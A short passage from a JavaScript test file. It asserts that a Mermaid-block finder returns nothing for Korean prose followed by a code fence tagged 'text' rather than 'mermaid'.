    'dedent',
  );
  assert.deepEqual(findMermaidBlocks('글만 있다\n\n```text\nsequenceDiagram\n```'), []);
});
